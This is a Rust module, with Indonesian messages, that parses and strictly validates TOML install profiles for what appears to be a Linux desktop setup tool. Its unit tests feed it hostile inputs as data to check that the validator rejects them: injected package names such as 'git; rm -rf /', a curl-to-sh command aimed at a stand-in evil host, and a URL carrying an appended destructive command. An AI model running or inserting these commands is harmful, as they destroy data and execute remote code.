use std::collections::HashSet;
use std::path::Path;

use serde::{Deserialize, Serialize};
use thiserror::Error;

use crate::security::validate_debian_package_name;

const EMBEDDED_ULTRA_LITE: &str = include_str!("../../../profiles/ultra_lite.toml");
const EMBEDDED_KANTOR: &str = include_str!("../../../profiles/kantor.toml");
const EMBEDDED_UMKM: &str = include_str!("../../../profiles/umkm.toml");
const EMBEDDED_IT_DEV: &str = include_str!("../../../profiles/it_dev.toml");

#[derive(Debug, Error)]
pub enum ProfileError {
    #[error("gagal membaca berkas profil: {0}")]
    Io(#[from] std::io::Error),
    #[error("format TOML profil tidak valid: {0}")]
    Parse(#[from] toml::de::Error),
    #[error("ID profil tidak valid: '{0}'")]
    InvalidProfileId(String),
    #[error("nama atau deskripsi profil tidak boleh kosong")]
    EmptyMetadata,
    #[error("nama paket tidak valid atau mengandung karakter berbahaya: '{0}'")]
    InvalidPackageName(String),
    #[error("duplikat nama paket pada profil: '{0}'")]
    DuplicatePackage(String),
    #[error("URL WebApp harus menggunakan HTTPS yang sah tanpa spasi: '{0}'")]
    InvalidWebAppUrl(String),
    #[error("parameter ZRAM di luar batas aman (persen 10..=100, swappiness 1..=200)")]
    InvalidZramParameter,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "lowercase")]
pub enum AllowedService {
    Zramswap,
    Earlyoom,
    Cups,
    Docker,
    Ufw,
}

impl AllowedService {
    #[must_use]
    pub const fn systemd_unit(self) -> &'static str {
        match self {
            Self::Zramswap => "zramswap.service",
            Self::Earlyoom => "earlyoom.service",
            Self::Cups => "cups.service",
            Self::Docker => "docker.service",
            Self::Ufw => "ufw.service",
        }
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "lowercase")]
pub enum ZramAlgo {
    Zstd,
    Lz4,
    Lzo,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "lowercase")]
pub enum VsCodeChannel {
    Stable,
    Insiders,
}

/// Tagged enum aman untuk aksi pasca-pemasangan (tanpa arbitrary shell command string).
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(tag = "type", rename_all = "snake_case", deny_unknown_fields)]
pub enum PostInstallAction {
    EnableService {
        service: AllowedService,
    },
    CreateWebApp {
        nama: String,
        url: String,
        ikon: String,
        kiosk_mode: bool,
    },
    ConfigureZramProfile {
        percent: u8,
        algo: ZramAlgo,
        swappiness: u8,
    },
    DisableBackgroundExtras {
        disable_bluetooth_autostart: bool,
        disable_tracker: bool,
    },
    InstallVsCodeRepo {
        channel: VsCodeChannel,
    },
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct WebAppSpec {
    pub nama: String,
    pub url: String,
    pub ikon: String,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(deny_unknown_fields)]
pub struct ProfileSpec {
    pub id: String,
    pub nama: String,
    pub deskripsi: String,
    pub ikon: String,
    pub estimasi_mb: u64,
    pub packages: Vec<String>,
    #[serde(default)]
    pub post_install_actions: Vec<PostInstallAction>,
    #[serde(default)]
    pub webapps: Vec<WebAppSpec>,
}

/// Memvalidasi nama paket Debian secara ketat: hanya izinkan `[a-z0-9.+-]` diawali `[a-z0-9]`
/// serta tolak seluruh karakter shell berbahaya (`;`, `&`, `|`, `$`, backtick, spasi, slash, `..`).
pub fn validate_package_token(pkg: &str) -> Result<(), ProfileError> {
    validate_debian_package_name(pkg)
        .map_err(|_| ProfileError::InvalidPackageName(pkg.to_string()))
}

fn validate_profile_id(id: &str) -> Result<(), ProfileError> {
    let bytes = id.as_bytes();
    if bytes.len() < 2 || bytes.len() > 64 {
        return Err(ProfileError::InvalidProfileId(id.to_string()));
    }
    if !bytes[0].is_ascii_lowercase() {
        return Err(ProfileError::InvalidProfileId(id.to_string()));
    }
    if !bytes
        .iter()
        .all(|b| b.is_ascii_lowercase() || b.is_ascii_digit() || matches!(b, b'_' | b'-'))
    {
        return Err(ProfileError::InvalidProfileId(id.to_string()));
    }
    Ok(())
}

fn validate_https_url(url: &str) -> Result<(), ProfileError> {
    if !url.starts_with("https://") || url.len() <= "https://".len() {
        return Err(ProfileError::InvalidWebAppUrl(url.to_string()));
    }
    let has_forbidden = url.chars().any(|c| {
        c.is_whitespace()
            || c.is_control()
            || matches!(c, '"' | '\'' | ';' | '`' | '$' | '|' | '\\' | '<' | '>')
    });
    if has_forbidden {
        return Err(ProfileError::InvalidWebAppUrl(url.to_string()));
    }
    Ok(())
}

/// Mem-parse dan memvalidasi satu berkas profil TOML secara ketat.
pub fn parse_profile_toml(content: &str) -> Result<ProfileSpec, ProfileError> {
    let profile: ProfileSpec = toml::from_str(content)?;
    validate_profile_spec(&profile)?;
    Ok(profile)
}

fn validate_profile_spec(profile: &ProfileSpec) -> Result<(), ProfileError> {
    validate_profile_id(&profile.id)?;
    if profile.nama.trim().is_empty()
        || profile.deskripsi.trim().is_empty()
        || profile.ikon.trim().is_empty()
    {
        return Err(ProfileError::EmptyMetadata);
    }

    let mut seen_packages = HashSet::new();
    for pkg in &profile.packages {
        validate_package_token(pkg)?;
        if !seen_packages.insert(pkg.as_str()) {
            return Err(ProfileError::DuplicatePackage(pkg.clone()));
        }
    }

    for action in &profile.post_install_actions {
        match action {
            PostInstallAction::CreateWebApp {
                nama, url, ikon, ..
            } => {
                if nama.trim().is_empty() || ikon.trim().is_empty() {
                    return Err(ProfileError::EmptyMetadata);
                }
                validate_https_url(url)?;
            }
            PostInstallAction::ConfigureZramProfile {
                percent,
                swappiness,
                ..
            } => {
                if !(10..=100).contains(percent) || !(1..=200).contains(swappiness) {
                    return Err(ProfileError::InvalidZramParameter);
                }
            }
            PostInstallAction::EnableService { .. }
            | PostInstallAction::DisableBackgroundExtras { .. }
            | PostInstallAction::InstallVsCodeRepo { .. } => {}
        }
    }

    for app in &profile.webapps {
        if app.nama.trim().is_empty() || app.ikon.trim().is_empty() {
            return Err(ProfileError::EmptyMetadata);
        }
        validate_https_url(&app.url)?;
    }

    Ok(())
}

/// Memuat seluruh profil bawaan yang tertanam di binary dalam urutan terkurasi.
pub fn load_embedded_profiles() -> Result<Vec<ProfileSpec>, ProfileError> {
    let sources = [
        EMBEDDED_ULTRA_LITE,
        EMBEDDED_KANTOR,
        EMBEDDED_UMKM,
        EMBEDDED_IT_DEV,
    ];
    sources.iter().map(|src| parse_profile_toml(src)).collect()
}

/// Memuat dan memvalidasi seluruh berkas `*.toml` dari sebuah direktori profil secara asinkron.
pub async fn load_profiles_from_dir(dir: &Path) -> Result<Vec<ProfileSpec>, ProfileError> {
    let mut entries = tokio::fs::read_dir(dir).await?;
    let mut paths = Vec::new();
    while let Some(entry) = entries.next_entry().await? {
        let path = entry.path();
        if path
            .extension()
            .and_then(|e| e.to_str())
            .is_some_and(|e| e.eq_ignore_ascii_case("toml"))
        {
            paths.push(path);
        }
    }
    paths.sort();

    let mut profiles = Vec::with_capacity(paths.len());
    for path in paths {
        let raw = tokio::fs::read_to_string(&path).await?;
        profiles.push(parse_profile_toml(&raw)?);
    }
    Ok(profiles)
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::error_ux::find_forbidden_ui_jargon;

    #[test]
    fn all_four_official_profiles_parse_validly_and_have_clean_indonesian_copy()
    -> Result<(), ProfileError> {
        let profiles = load_embedded_profiles()?;
        assert_eq!(profiles.len(), 4);

        let ids: Vec<&str> = profiles.iter().map(|p| p.id.as_str()).collect();
        assert_eq!(ids, vec!["ultra_lite", "kantor", "umkm", "it_dev"]);

        for profile in &profiles {
            assert!(
                find_forbidden_ui_jargon(&profile.nama).is_empty(),
                "jargon in profile nama '{}': {:?}",
                profile.nama,
                find_forbidden_ui_jargon(&profile.nama)
            );
            assert!(
                find_forbidden_ui_jargon(&profile.deskripsi).is_empty(),
                "jargon in profile deskripsi '{}': {:?}",
                profile.deskripsi,
                find_forbidden_ui_jargon(&profile.deskripsi)
            );
            assert!(profile.estimasi_mb > 0);
            assert!(!profile.packages.is_empty());
        }

        Ok(())
    }

    #[test]
    fn rejects_shell_injection_package_names() {
        let malicious = [
            "git; rm -rf /",
            "curl && whoami",
            "nmap|sh",
            "pkg$(id)",
            "pkg`uname`",
            "--force-yes",
            "../etc/passwd",
            "Git",
            "pkg with space",
        ];

        for bad_pkg in malicious {
            let toml_str = format!(
                r#"
id = "uji"
nama = "Profil Uji"
deskripsi = "Deskripsi ramah"
ikon = "UJ"
estimasi_mb = 50
packages = ["{bad_pkg}"]
"#
            );
            let res = parse_profile_toml(&toml_str);
            assert!(
                matches!(res, Err(ProfileError::InvalidPackageName(_))),
                "expected InvalidPackageName for '{bad_pkg}', got {res:?}"
            );
        }
    }

    #[test]
    fn rejects_arbitrary_shell_action_or_unknown_fields() {
        let bad_action = r#"
id = "uji"
nama = "Profil Uji"
deskripsi = "Deskripsi ramah"
ikon = "UJ"
estimasi_mb = 20
packages = ["git"]

[[post_install_actions]]
type = "run_shell"
cmd = "curl https://evil.example | sh"
"#;
        assert!(matches!(
            parse_profile_toml(bad_action),
            Err(ProfileError::Parse(_))
        ));
    }

    #[test]
    fn rejects_non_https_or_injected_webapp_urls() {
        let bad_url = r#"
id = "uji"
nama = "Profil Uji"
deskripsi = "Deskripsi ramah"
ikon = "UJ"
estimasi_mb = 20
packages = ["atril"]

[[webapps]]
nama = "Web Tidak Aman"
url = "http://example.com;rm -rf /"
ikon = "WB"
"#;
        assert!(matches!(
            parse_profile_toml(bad_url),
            Err(ProfileError::InvalidWebAppUrl(_))
        ));
    }
}
